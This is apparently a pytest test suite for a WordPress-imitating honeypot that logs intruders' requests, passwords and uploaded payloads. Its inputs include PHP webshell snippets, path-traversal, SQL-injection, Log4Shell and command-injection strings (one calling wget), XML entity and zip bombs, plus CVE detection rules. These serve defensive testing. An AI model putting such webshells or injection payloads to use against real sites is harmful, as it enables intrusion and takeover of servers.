import io
import json
import re
import threading
import xmlrpc.client
import zipfile

import pytest

from decoypress.posts import backfill


def make_zip(files):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, data in files.items():
            z.writestr(name, data)
    return buf.getvalue()


# --- Recording --------------------------------------------------------------------------


def test_unknown_urls_and_bodies_are_recorded(client, last):
    r = client.post("/some/thing.php?x=1", content=b"cmd=id")
    assert r.status_code == 404
    e = last()
    assert (e["ip"], e["method"], e["path"], e["query"]) == ("203.0.113.7", "POST", "/some/thing.php", "x=1")
    assert e["body"] == b"cmd=id"
    assert "not-found" in json.loads(e["tags"])


def test_log_lines_cannot_be_forged(client, cfg):
    evil = 'x\n{"ts":1,"ip":"8.8.8.8","severity":"attack"}'
    client.post("/wp-login.php", data={"log": evil, "pwd": "p"}, headers={"User-Agent": "a\tb"})
    client.get("/%0a%7B%22ts%22:1,%22ip%22:%228.8.8.8%22")
    lines = (cfg.data_dir / "events.jsonl").read_text().splitlines()
    assert len(lines) == 2
    assert {json.loads(x)["ip"] for x in lines} == {"203.0.113.7"}
    assert all(list(json.loads(x))[:3] == ["ts", "ip", "severity"] for x in lines)


@pytest.mark.parametrize("value", ["", "nonsense", "1.2.3.4, 5.6.7.8", '"><script>'])
def test_invalid_client_address_is_never_stored(client, last, value):
    client.get("/", headers={"X-Real-IP": value})
    assert last()["ip"] == "0.0.0.0"


def test_oversized_body_is_refused_and_recorded(client, cfg, last):
    r = client.post("/x", content=b"a" * (cfg.max_body + 1))
    assert r.status_code == 413
    assert "oversized-body" in json.loads(last()["tags"])


@pytest.mark.parametrize("body,ctype", [
    (b"--x\r\ngarbage", "multipart/form-data; boundary=x"),
    (b"garbage", "multipart/form-data"),
    (b"&".join([b"a=1"] * 5000), "application/x-www-form-urlencoded"),
    (b"\xff\xfe\x00", "application/x-www-form-urlencoded"),
])
def test_malformed_bodies_never_break_it(client, last, body, ctype):
    r = client.post("/wp-login.php", content=body, headers={"Content-Type": ctype})
    assert r.status_code == 200
    assert last()["body_size"] == len(body)
    assert "internal-error" not in last()["tags"]


@pytest.mark.parametrize("path", [
    "/wp-admin/css/../../../secret.txt", "/wp-includes/%2e%2e/%2e%2e/secret.txt",
    "/..%2fsecret.txt", "/wp-content/%5c..%5c..%5csecret.txt", "/wp-includes/css%00.css",
    "/" + "a" * 3000 + ".css",
])
def test_static_files_stay_inside_assets(client, path):
    r = client.get(path)
    assert "TOPSECRET" not in r.text
    assert r.status_code in (403, 404)


def test_concurrent_requests_keep_their_own_data(client):
    def worker(n):
        for i in range(10):
            client.post("/wp-login.php", data={"log": f"u{n}", "pwd": f"p{n}-{i}"},
                        headers={"X-Real-IP": f"198.51.100.{n}"})
    threads = [threading.Thread(target=worker, args=(n,)) for n in range(1, 9)]
    [t.start() for t in threads]
    [t.join() for t in threads]
    rows = client.store.db.execute("SELECT * FROM credentials").fetchall()
    assert len(rows) == 80
    for r in rows:
        n = r["ip"].rsplit(".", 1)[1]
        assert r["username"] == f"u{n}" and r["password"].startswith(f"p{n}-")
        assert client.store.db.execute("SELECT ip FROM events WHERE id=?", (r["event_id"],)).fetchone()[0] == r["ip"]


# --- Looking like WordPress -----------------------------------------------------------------


def test_public_pages(client):
    home = client.get("/")
    assert home.status_code == 200
    assert 'content="WordPress 6.8.1"' in home.text
    assert home.headers["link"] == '<https://blog.test/wp-json/>; rel="https://api.w.org/"'
    assert "server" not in home.headers
    assert client.get("/2025/03/02/hello-world/").status_code == 200
    assert client.get("/?p=1").headers["location"] == "https://blog.test/2025/03/02/hello-world/"
    assert client.get("/feed/").headers["content-type"].startswith("application/rss+xml")
    assert client.get("/readme.html").text == "<html>readme</html>"
    assert client.get("/nope").status_code == 404
    assert client.get("/wp-config.php").text == ""


def test_every_admin_page_renders(admin):
    from decoypress.routes.admin import GENERIC
    names = [*GENERIC, "index.php", "plugins.php", "plugin-install.php", "theme-install.php",
             "themes.php", "plugin-editor.php", "theme-editor.php", "users.php", "user-new.php",
             "upload.php", "media-new.php"]
    for name in names:
        r = admin.get(f"/wp-admin/{name}")
        assert r.status_code == 200, name
        assert "Howdy" in r.text, name


def test_enumeration(client, last):
    assert client.get("/?author=1").headers["location"] == "https://blog.test/author/admin/"
    assert client.get("/?author=99").status_code == 404
    assert client.get("/?author=abc").status_code == 404
    users = client.get("/wp-json/wp/v2/users")
    assert [u["slug"] for u in users.json()] == ["admin", "editor"]
    assert "https:\\/\\/blog.test" in users.text  # PHP escapes slashes
    assert "user-enumeration" in json.loads(last()["tags"])
    assert client.get("/?rest_route=/wp/v2/users").json() == users.json()
    assert client.get("/wp-json/nope").json()["code"] == "rest_no_route"
    assert client.post("/wp-json/wp/v2/posts", json={"title": "x"}).status_code == 401


def test_only_configured_plugins_exist(client):
    r = client.get("/wp-content/plugins/elementor/readme.txt")
    assert "Stable tag: 3.18.2" in r.text
    assert client.get("/wp-content/plugins/not-there/readme.txt").status_code == 404


def test_reflected_input_is_escaped(client):
    x = "<script>alert(1)</script>"
    assert x not in client.get("/", params={"s": x}).text
    assert x not in client.post("/wp-login.php", data={"log": x, "pwd": "x"}).text
    assert x not in client.get("/wp-login.php", params={"redirect_to": '"' + x}).text


def test_stylesheets_are_combined(client):
    r = client.get("/wp-admin/load-styles.php?load%5Bchunk_0%5D=dashicons,lo&load%5Bchunk_1%5D=gin")
    assert "../wp-includes/fonts/x.woff2" in r.text and r.text.count("a{") == 2


# --- Logging in ----------------------------------------------------------------------------


def test_login_messages(client):
    r = client.post("/wp-login.php", data={"log": "bob", "pwd": "x"})
    assert "The username <strong>bob</strong> is not registered" in r.text
    r = client.post("/wp-login.php", data={"log": "admin", "pwd": "x"})
    assert "The password you entered for the username <strong>admin</strong> is incorrect" in r.text
    assert "wordpress_test_cookie" in r.headers["set-cookie"]


def test_success_after_threshold_and_from_elsewhere(client):
    def attempt(pw, ip="203.0.113.7"):
        return client.post("/wp-login.php", data={"log": "admin", "pwd": pw},
                           headers={"X-Real-IP": ip}).status_code
    assert [attempt(p) for p in ("a", "b", "c", "d")] == [200, 200, 302, 200]
    assert attempt("c", "198.51.100.1") == 302  # accepted pair works anywhere
    assert attempt("zzz", "198.51.100.1") == 200


def test_unknown_user_never_gets_in(client):
    assert {client.post("/wp-login.php", data={"log": "bob", "pwd": str(n)}).status_code
            for n in range(20)} == {200}


def test_success_can_be_disabled(client, cfg):
    cfg.allow_success = False
    assert {client.post("/wp-login.php", data={"log": "admin", "pwd": str(n)}).status_code
            for n in range(20)} == {200}


@pytest.mark.parametrize("target", [
    "https://evil.test/", "//evil.test", "/\\evil.test", "https://blog.test.evil.test/", "javascript:x"])
def test_no_open_redirect(client, target):
    for n in range(3):
        r = client.post("/wp-login.php", data={"log": "admin", "pwd": str(n), "redirect_to": target})
    assert r.headers["location"] == "https://blog.test/wp-admin/"


def test_admin_needs_a_valid_session(client, cfg):
    r = client.get("/wp-admin/plugins.php")
    assert r.status_code == 302 and "reauth=1" in r.headers["location"]
    forged = {"Cookie": f"wordpress_logged_in_{cfg.cookie_hash}=admin%7C9999999999%7Cx%7Cy"}
    assert client.get("/wp-admin/plugins.php", headers=forged).status_code == 302


# --- XML-RPC ----------------------------------------------------------------------------------


def call(client, method, *params):
    r = client.post("/xmlrpc.php", content=xmlrpc.client.dumps(params, method))
    return xmlrpc.client.loads(r.text)[0][0]


def test_xmlrpc_basics(client):
    r = client.get("/xmlrpc.php")
    assert r.status_code == 405 and r.text == "XML-RPC server accepts POST requests only."
    assert call(client, "demo.sayHello") == "Hello!"
    assert "wp.getUsersBlogs" in call(client, "system.listMethods")
    for body in (b"", b"<a", b"<x/>"):
        assert "faultCode" in client.post("/xmlrpc.php", content=body).text


def test_xmlrpc_entity_bomb_is_refused(client):
    bomb = b'<!DOCTYPE a [<!ENTITY x "xx"><!ENTITY y "&x;&x;">]><methodCall><methodName>&y;</methodName></methodCall>'
    assert "not well formed" in client.post("/xmlrpc.php", content=bomb).text


def test_xmlrpc_multicall_records_every_password(client, last):
    calls = [{"methodName": "wp.getUsersBlogs", "params": ["admin", f"pw{n}"]} for n in range(50)]
    result = call(client, "system.multicall", calls)
    assert len(result) == 50 and result[0]["faultCode"] == 403
    rows = client.store.db.execute("SELECT password, event_id FROM credentials").fetchall()
    assert [r[0] for r in rows] == [f"pw{n}" for n in range(50)]
    assert {r[1] for r in rows} == {last()["id"]}
    assert "xmlrpc-multicall" in json.loads(last()["tags"])


def test_xmlrpc_login_and_upload(client):
    for n in range(2):
        with pytest.raises(xmlrpc.client.Fault):
            call(client, "wp.getUsersBlogs", "admin", str(n))
    assert call(client, "wp.getUsersBlogs", "admin", "good")[0]["isAdmin"] is True
    up = call(client, "wp.uploadFile", 1, "admin", "good",
              {"name": "../../x.php", "type": "image/png", "bits": xmlrpc.client.Binary(b"<?php echo 'ok-1';")})
    assert up["url"].startswith("https://blog.test/wp-content/uploads/")
    assert client.get(up["url"]).text == "ok-1"


def posts(client):
    return [dict(r) for r in client.store.db.execute("SELECT * FROM posts ORDER BY id")]


def test_posts_by_intruders_are_kept_but_never_published(admin, last):
    spam = {"title": "Cheap <b>pills</b>", "description": 'Buy <a href="https://spam.test/a?b=1">here</a>.',
            "mt_text_more": "More at http://other.test/x."}
    login = ("admin", "guess2")
    number = call(admin, "metaWeblog.newPost", "1", *login, spam, True)
    [p] = posts(admin)
    assert p["event_id"] == last()["id"] and p["source"] == "metaWeblog.newPost"
    assert p["title"] == "Cheap <b>pills</b>" and p["content"].endswith("\n\nMore at http://other.test/x.")
    assert json.loads(p["links"]) == ["https://spam.test/a?b=1", "http://other.test/x"]
    for path in ("/", f"/?p={number}", "/feed/", "/wp-json/wp/v2/posts", "/?s=pills"):
        assert "spam.test" not in admin.get(path).text, path


@pytest.mark.parametrize("method, params", [
    ("wp.newPost", (1, "U", "P", {"post_title": "T", "post_content": "C"})),
    ("wp.editPost", (1, "U", "P", 5, {"post_title": "T", "post_content": "C"})),
    ("wp.newPage", (1, "U", "P", {"title": "T", "description": "C"}, True)),
    ("wp.editPage", (1, 7, "U", "P", {"title": "T", "description": "C"}, True)),
    ("metaWeblog.editPost", (5, "U", "P", {"title": "T", "description": xmlrpc.client.Binary(b"C")})),
    ("blogger.newPost", ("key", 1, "U", "P", "<title>T</title>C", True)),
])
def test_every_xmlrpc_way_to_post(admin, method, params):
    params = tuple({"U": "admin", "P": "guess2"}.get(p, p) if isinstance(p, str) else p for p in params)
    call(admin, method, *params)
    call(admin, "system.multicall", [{"methodName": method, "params": list(params)}] * 2)
    assert [(p["source"], p["title"], p["content"]) for p in posts(admin)] == [(method, "T", "C")] * 3


def test_posts_through_rest_and_admin(admin, last):
    admin.post("/wp-json/wp/v2/posts", json={"title": {"raw": "T1"}, "content": "C1"})
    admin.post("/?rest_route=/wp/v2/pages/3", data={"title": "T2", "content": "C2"})
    admin.post("/wp-admin/post.php", data={"action": "editpost", "post_title": "T3", "content": "C3"})
    assert [(p["title"], p["content"]) for p in posts(admin)] == [("T1", "C1"), ("T2", "C2"), ("T3", "C3")]
    # Strange input: always recorded, never an error
    for body in (b'{"title":"\\ud800x","content":"y"}', b"[" * 100000, b"[1]", b'{"title":5}', b"\xff"):
        before = last()["id"]
        r = admin.post("/wp-json/wp/v2/posts", content=body, headers={"Content-Type": "application/json"})
        assert r.status_code == 201 and last()["id"] == before + 1
    assert [p["title"] for p in posts(admin)][3:] == ["?x"]


def test_refused_posts_are_not_listed(client):
    with pytest.raises(xmlrpc.client.Fault):
        call(client, "metaWeblog.newPost", 1, "nobody", "x", {"title": "T"}, True)
    client.post("/wp-json/wp/v2/posts", json={"title": "T"})
    client.post("/wp-admin/post.php", data={"post_title": "T"})
    assert posts(client) == []


def test_earlier_posts_are_found_once(admin):
    long = "word " * 30000  # larger than the part of a body kept with the request
    for text in ("short", long):
        call(admin, "metaWeblog.newPost", 1, "admin", "guess2", {"title": "T", "description": text}, True)
    before = posts(admin)
    db = admin.store.db
    db.execute("DELETE FROM posts")
    db.execute("DELETE FROM meta WHERE key='posts-backfilled'")
    assert backfill(admin.store, admin.hp.vault) == 2
    assert posts(admin) == before and before[1]["content"] == long
    assert backfill(admin.store, admin.hp.vault) == 0


def test_pingback_is_recorded_not_fetched(client, last, monkeypatch):
    import socket
    monkeypatch.setattr(socket, "create_connection", lambda *a, **k: pytest.fail("outbound connection"))
    with pytest.raises(xmlrpc.client.Fault):
        call(client, "pingback.ping", "http://victim.test/", "https://blog.test/?p=1")
    assert "pingback-abuse" in json.loads(last()["tags"])
    assert b"victim.test" in last()["body"]


# --- After logging in: uploads and backdoors ---------------------------------------------------


def test_plugin_upload_to_webshell(admin, last, cfg):
    shell = b"<?php\n/*\nPlugin Name: Handy Tool\nVersion: 1.2\n*/\n@eval($_POST['c']);"
    data = make_zip({"handy/handy.php": shell, "handy/check.php": b"<?php echo md5('abc');"})
    r = admin.post("/wp-admin/update.php?action=upload-plugin", files={"pluginzip": ("handy.zip", data)})
    assert "Plugin installed successfully." in r.text
    assert "handy%2Fhandy.php" in r.text
    sha = admin.store.db.execute("SELECT sha256 FROM sightings").fetchone()[0]
    assert admin.hp.vault.preview(sha, len(data) + 1) == data
    stored = [p for p in cfg.data_dir.rglob("*") if p.is_file() and "payloads" in p.parts]
    assert [p.suffix for p in stored] == [".gz"]

    r = admin.post("/wp-content/plugins/handy/handy.php", data={"c": "system('id');"})
    assert (r.status_code, r.text) == (200, "")
    assert last()["severity"] == "attack" and "webshell-access" in last()["tags"]
    assert admin.get("/wp-content/plugins/handy/check.php").text == "900150983cd24fb0d6963f7d28e17f72"


@pytest.mark.parametrize("source", [
    b"<?php echo '<script>alert(1)</script>';", b"<?php echo '<a href=//evil.test>x</a>';",
    b"<html><h1>Sign in to your bank</h1></html>", b"<?php echo 'https://evil.test/x';"])
def test_uploaded_markup_is_never_served(admin, source):
    data = make_zip({"p/index.html": source, "p/p.php": source})
    admin.post("/wp-admin/update.php?action=upload-plugin", files={"pluginzip": ("p.zip", data)})
    for name in ("index.html", "p.php"):
        r = admin.get(f"/wp-content/plugins/p/{name}")
        assert (r.status_code, r.text) == (200, "")


def test_hostile_archives(admin):
    bomb = make_zip({"b/b.php": b"\0" * 60_000_000})
    evil = make_zip({"../../../etc/cron.d/x": b"x", "/abs.php": b"x", "ok/ok.php": b"<?php"})
    for data in (bomb, evil, b"PK\x03\x04broken", b""):
        r = admin.post("/wp-admin/update.php?action=upload-plugin", files={"pluginzip": ("a.zip", data)})
        assert r.status_code == 200
    paths = [r[0] for r in admin.store.db.execute("SELECT path FROM planted")]
    assert paths and all(p.startswith("/wp-content/plugins/") and ".." not in p for p in paths)


def test_file_editor(admin):
    r = admin.post("/wp-admin/admin-ajax.php", data={
        "action": "edit-theme-plugin-file", "theme": "twentytwentyfive", "file": "functions.php",
        "newcontent": "<?php system($_GET['x']);"})
    assert r.json()["success"] is True
    assert admin.store.db.execute("SELECT filename FROM sightings").fetchone()[0] == "functions.php"
    r = admin.get("/wp-content/themes/twentytwentyfive/functions.php?x=id")
    assert (r.status_code, r.text) == (200, "")


def test_payload_quota(client, cfg):
    client.hp.vault.quota = 100
    sha = client.hp.vault.put(bytes(range(256)) * 10)
    assert client.hp.vault.preview(sha) is None
    assert client.store.db.execute("SELECT size, stored_size FROM payloads").fetchone()[:] == (2560, 0)


# --- Classification ----------------------------------------------------------------------------


@pytest.mark.parametrize("method,url,kw,tag", [
    ("POST", "/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php", {}, "CVE-2020-25213"),
    ("POST", "/wp-admin/admin-ajax.php", {"data": {"action": "super_submit_form"}}, "CVE-2026-14894"),
    ("POST", "/wp-admin/admin-ajax.php", {"data": {"action": "wwlc_file_upload_handler"}}, "CVE-2026-27540"),
    ("GET", "/", {"headers": {"Cookie": "litespeed_hash=abc"}}, "CVE-2024-28000"),
    ("GET", "/wp-json/wp/v2/posts/1?id=1abc", {}, "CVE-2017-1001000"),
    ("GET", "/?x=%2524%257Bjndi:ldap://a%257D", {}, "CVE-2021-44228"),
    ("GET", "/index.php?%ADd+allow_url_include%3d1", {}, "CVE-2024-4577"),
    ("GET", "/.env", {}, "secret-files"),
    ("GET", "/wp-config.php.bak", {}, "config-leak"),
    ("GET", "/?id=1%20UNION%20ALL%20SELECT%201,2", {}, "sql-injection"),
    ("GET", "/?f=../../../etc/passwd", {}, "path-traversal"),
    ("POST", "/a", {"content": "x=1;wget http://a/b"}, "command-injection"),
    ("GET", "/wp-content/uploads/a.php", {}, "php-in-uploads"),
    ("GET", "/alfa.php", {}, "webshell-search"),
    ("GET", "/", {"headers": {"User-Agent": "WPScan v3"}}, "scanner"),
])
def test_rules(client, last, method, url, kw, tag):
    client.request(method, url, **kw)
    assert tag in json.loads(last()["tags"])


def test_ordinary_visits_are_not_attacks(client):
    for path in ("/", "/2025/03/02/hello-world/", "/?s=select+a+workbench", "/feed/", "/robots.txt",
                 "/favicon.ico", "/nope", "/wp-login.php", "/wp-admin/", "/wp-admin/about.php",
                 "/wp-json/", "/category/uncategorized/"):
        client.get(path)
    bad = client.store.db.execute("SELECT path, tags FROM events WHERE severity='attack'").fetchall()
    assert [tuple(r) for r in bad] == []


def test_browsing_our_own_pages_is_an_ordinary_visit(client, last):
    """Whatever our pages link to must exist, and loading it must not look suspicious."""
    todo, seen = ["/"], set()
    while todo:
        path = todo.pop()
        if path in seen:
            continue
        seen.add(path)
        r = client.get(path)
        if path.startswith(("/wp-includes/", "/wp-content/themes/")):
            continue  # from the WordPress release, which the tests don't download
        assert r.status_code == 200, path
        assert last()["severity"] == "info", (path, last()["tags"])
        if r.headers["content-type"].startswith("text/html"):
            # Stylesheets and links that people can click; not the API links in <link rel>.
            found = re.findall(r"<link rel='stylesheet'[^>]*href='([^']+)", r.text)
            found += re.findall(r'<a [^>]*href="([^"]+)', r.text)
            todo += [u.removeprefix("https://blog.test") or "/" for u in found
                     if u.startswith("https://blog.test")]
    assert "/wp-content/plugins/contact-form-7/includes/css/styles.css?ver=5.7.1" in seen
    assert "/author/admin/" in seen


def test_plugin_files_only_for_installed_plugins(client, cfg):
    path = "/wp-content/plugins/contact-form-7/includes/css/styles.css"
    r = client.get(path)
    assert r.headers["content-type"].startswith("text/css") and "x-powered-by" not in r.headers
    del cfg.plugins["contact-form-7"]
    assert client.get(path).status_code == 404


def test_file_manager_lure(client, last):
    r = client.post("/wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php",
                    files={"upload[]": ('x".php', b"<?php echo 'yes';")}, data={"cmd": "upload"})
    url = r.json()["added"][0]["url"]
    assert url.startswith("https://blog.test/wp-content/plugins/wp-file-manager/lib/files/x")
    assert "file-upload" in last()["tags"]


# --- Retention ------------------------------------------------------------------------------------


def test_purge(admin, cfg):
    admin.post("/wp-admin/media-new.php", files={"async-upload": ("a.txt", b"hello there " * 20)})
    admin.post("/wp-admin/post.php", data={"post_title": "T"})
    db = admin.store.db
    for table, col in [("events", "ts"), ("posts", "ts"), ("event_tags", "ts"), ("credentials", "ts"), ("accepted", "ts"),
                       ("sightings", "ts"), ("planted", "ts"), ("payloads", "first_seen")]:
        db.execute(f"UPDATE {table} SET {col}={col}-100*86400")
    assert admin.store.purge(90) == 5
    for table in ("events", "posts", "event_tags", "credentials", "accepted", "sightings", "planted", "payloads"):
        assert db.execute(f"SELECT COUNT(*) FROM {table}").fetchone()[0] == 0, table
    assert not [p for p in (cfg.data_dir / "payloads").rglob("*") if p.is_file()]
